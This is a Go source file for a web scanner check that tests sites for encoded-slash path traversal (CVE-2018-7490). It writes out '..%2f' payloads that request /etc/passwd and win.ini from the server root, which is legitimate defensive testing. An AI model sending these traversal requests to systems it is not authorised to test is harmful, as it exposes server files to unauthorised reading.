package apps

import (
	"context"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(EncodedTraversal{}) }

const ruleEncodedTraversal = "app.encoded-slash-traversal"

// encodedClimbs read a file every system has from the server's root,
// climbing with "..%2f": servers that decode the slash after checking the
// path for "../" serve it. Eight levels reach / from any usual document
// root.
var encodedClimbs = []struct{ path, file string }{
	{"/" + strings.Repeat("..%2f", 8) + "etc/passwd", "/etc/passwd"},
	{"/" + strings.Repeat("..%2f", 8) + "windows/win.ini", "win.ini"},
}

// EncodedTraversal checks for servers that serve files outside their root
// when the path climbs with encoded slashes ("..%2f"): they look for
// "../" before decoding. uWSGI's PHP plugin before 2.0.17 is the known
// case (CVE-2018-7490); uWSGI names itself nowhere, so the check runs on
// every site, and the finding names the flaw rather than the product.
//
// It requests /etc/passwd and win.ini through eight "..%2f", the paths
// sent as written: a passwd line or win.ini's section is the finding.
// Two GET requests; reads only. Validated on uWSGI 2.0.16 and 2.0.17 in
// test/labs/uwsgi.
type EncodedTraversal struct{}

func (EncodedTraversal) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.encoded-traversal",
		Name: "Path traversal through encoded slashes (CVE-2018-7490)",
		Description: "Requests /etc/passwd and win.ini from the root through \"..%2f\" (as uWSGI's PHP plugin before " +
			"2.0.17 serves them): the file in the response means files outside the document root can be read. Reads only.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "uwsgi", "traversal", "disclosure"},
		Rules:         []string{ruleEncodedTraversal},
	}
}

func (EncodedTraversal) Run(ctx context.Context, env *engine.Env) error {
	for _, c := range encodedClimbs {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		req, err := rawRequest(ctx, env, http.MethodGet, c.path, "")
		if err != nil {
			return nil
		}
		ex, err := env.HTTP.Do(req)
		if err != nil {
			continue
		}
		m := passwdLine.Find(ex.Body)
		if m == nil {
			m = inject.WinINI.Find(ex.Body)
		}
		if m == nil {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = c.path
		ev.Highlight = string(m)
		ev.Data = map[string]string{"file": c.file, "shown": c.file + ", outside the document root, was served through ..%2f"}
		env.Emit(finding.Finding{RuleID: ruleEncodedTraversal, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: (&url.URL{Scheme: env.Target.Scheme, Host: env.Target.Host, Path: "/"}).String(),
				Method: http.MethodGet},
			Evidence: ev})
		return nil
	}
	return nil
}
